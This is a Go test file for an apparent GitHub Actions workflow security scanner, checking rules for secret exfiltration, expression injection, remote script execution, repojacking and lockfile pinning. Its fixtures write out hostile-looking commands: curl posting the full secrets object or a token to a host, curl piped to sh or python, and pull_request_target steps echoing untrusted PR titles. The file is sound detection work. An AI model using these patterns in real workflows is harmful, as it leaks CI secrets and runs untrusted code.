	if got := run(t, "known-vulnerable-action", files("o/r@"+sha), on); len(got) != 0 {
		t.Fatalf("sha resolved to patched tag flagged: %+v", got)
	}

	on.reachable = false
	if got := run(t, "impostor-commit", files("o/r@"+sha), on); len(got) != 1 || got[0].Severity != findings.Critical {
		t.Fatalf("impostor: %+v", got)
	}

	on.info = rules.RepoInfo{Exists: false}
	if got := run(t, "archived-action", files("o/r@v1"), on); len(got) != 1 || got[0].Severity != findings.High {
		t.Fatalf("missing repo: %+v", got)
	}
	on.info = rules.RepoInfo{Exists: true, FullName: "new/r"}
	if got := run(t, "archived-action", files("o/r@v1"), on); len(got) != 1 || !strings.Contains(got[0].Message, "redirects") {
		t.Fatalf("renamed repo: %+v", got)
	}
}

// Regressions found by the independent review of the v2 PR.
func TestReviewRegressions(t *testing.T) {
	job := func(on, body string) map[string]string {
		return map[string]string{wf: "on: " + on + "\njobs:\n  a:\n    runs-on: ubuntu-latest\n" + body}
	}
	steps := func(run string) string { return "    steps:\n      - run: |\n          " + run + "\n" }

	check(t, "suspicious-exfiltration", []tc{
		{name: "API auth with a secret is not exfiltration", files: job("push", steps(`curl -H "Authorization: Bearer ${{ secrets.SLACK_TOKEN }}" https://slack.com/api/chat.postMessage`)), want: 0},
		{name: "nc must be a whole word (aws s3 sync)", files: job("push", steps(`aws s3 sync ./dist "s3://${{ secrets.BUCKET }}/site"`)), want: 0},
		{name: "decoding a stored secret", files: job("push", steps(`echo "${{ secrets.KEYSTORE_B64 }}" | base64 -d > keystore.jks`)), want: 0},
		{name: "encoding a secret still flagged", files: job("push", steps(`echo "${{ secrets.TOKEN }}" | base64`)), want: 1, sev: findings.High},
		{name: "full secret set to network still flagged", files: job("push", steps(`curl -d '${{ toJSON(secrets) }}' https://example.com`)), want: 1, sev: findings.Critical},
		{name: "secret in a request body is low", files: job("push", steps(`curl -d "token=${{ secrets.TOKEN }}" https://example.com`)), want: 1, sev: findings.Low},
	})

	check(t, "expression-injection", []tc{
		{name: "tainted workflow env via ${{ env.X }}", want: 1, sev: findings.Critical, msg: "env.TITLE", files: map[string]string{
			wf: "on: pull_request_target\nenv:\n  TITLE: ${{ github.event.pull_request.title }}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ${{ env.TITLE }}\n"}},
		{name: "clean env via ${{ env.X }}", want: 0, files: map[string]string{
			wf: "on: pull_request_target\nenv:\n  TITLE: hello\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ${{ env.TITLE }}\n"}},
		{name: "bot actor check is not a gate", want: 1, sev: findings.Critical,
			files: job("pull_request_target", "    if: github.actor == 'dependabot[bot]'\n"+steps(`echo "${{ github.event.pull_request.title }}"`))},
		{name: "fork == true is not a same-repo gate", want: 1, sev: findings.Critical,
			files: job("pull_request_target", "    if: github.event.pull_request.head.repo.fork == true\n"+steps(`echo "${{ github.event.pull_request.title }}"`))},
		{name: "fork == false is a gate", want: 1, sev: findings.High,
			files: job("pull_request_target", "    if: github.event.pull_request.head.repo.fork == false\n"+steps(`echo "${{ github.event.pull_request.title }}"`))},
		{name: "contains(fromJSON) on a label is not an actor gate", want: 1, sev: findings.Critical,
			files: job("pull_request_target", "    if: contains(fromJSON('[\"a\"]'), github.event.action)\n"+steps(`echo "${{ github.event.pull_request.title }}"`))},
		{name: "human actor allow-list is a gate", want: 1, sev: findings.High,
			files: job("pull_request_target", "    if: github.actor == 'octocat'\n"+steps(`echo "${{ github.event.pull_request.title }}"`))},
		{name: "folded scalar reports the right line", want: 1, line: 9, files: map[string]string{
			wf: "on: issues\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: >\n          echo one\n\n          echo ${{ github.event.issue.title }}\n"}},
	})

	check(t, "remote-script-execution", []tc{
		{name: "piping JSON into python -c", files: job("push", steps(`curl -s https://api.github.com/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'`)), want: 0},
		{name: "piping into node -e", files: job("push", steps(`curl -s https://example.com/x | node -e 'process.stdin.pipe(process.stdout)'`)), want: 0},
		{name: "piping a script into python", files: job("push", steps(`curl -s https://example.com/install.py | python3`)), want: 1},
		{name: "curl | sh", files: job("push", steps(`curl -fsSL https://example.com/install.sh | sh`)), want: 1},
	})

	check(t, "unpinned-action", []tc{
		{name: "SLSA generator must be called by tag", want: 0, files: map[string]string{
			wf: "on: push\njobs:\n  p:\n    uses: slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@v2.0.0\n"}},
	})

	// A 404 for a repository whose owner exists is not proof of repojacking.
	files := map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: o/r@v1\n"}
	on := fakeOnline{reachable: true, info: rules.RepoInfo{Exists: false, OwnerExists: true}}
	if got := run(t, "archived-action", files, on); len(got) != 1 || got[0].Severity != findings.Low || got[0].Confidence != findings.ConfLow {
		t.Fatalf("invisible repo should be low/low-confidence: %+v", got)
	}
}

// Inserting an unrelated step must not change the fingerprints of findings
// below it, or baselines would break on every edit.
func TestFingerprintStableAcrossStepInsertion(t *testing.T) {
	const head = "on: issues\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
	const vuln = "      - run: echo ${{ github.event.issue.title }}\n"
	fp := func(src string) []string {
		r := repo(t, map[string]string{wf: src})
		var out []string
		for _, f := range engine.Run(context.Background(), r, "", engine.Options{Only: []string{"expression-injection"}}) {
			out = append(out, f.Fingerprint)
		}
		return out
	}
	a, b := fp(head+vuln), fp(head+"      - run: echo zero\n"+vuln)
	if len(a) != 1 || len(b) != 1 || a[0] != b[0] {
		t.Fatalf("fingerprint changed: %v vs %v", a, b)
	}
	// Two identical steps are still two findings.
	if two := fp(head + vuln + vuln); len(two) != 2 || two[0] == two[1] {
		t.Fatalf("identical steps must stay distinct: %v", two)
	}
}

func TestLockfileCountsAsPinned(t *testing.T) {
	src := "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/thing@v1.2.0\n        with:\n          token: ${{ secrets.NPM_TOKEN }}\n"
	if got := run(t, "secrets-exposure", map[string]string{wf: src, ".github/workflows/actions.lock": lockSrc}, nil); len(got) != 0 {
		t.Errorf("locked action should not be secrets-exposure: %+v", got)
	}
	if got := run(t, "secrets-exposure", map[string]string{wf: src}, nil); len(got) != 1 {
		t.Errorf("unlocked tag with a secret should be reported: %+v", got)
	}
	if got := run(t, "missing-lockfile", map[string]string{wf: src, ".github/workflows/actions.lock": lockSrc}, nil); len(got) != 0 {
		t.Errorf("missing-lockfile with a lockfile: %+v", got)
	}
}
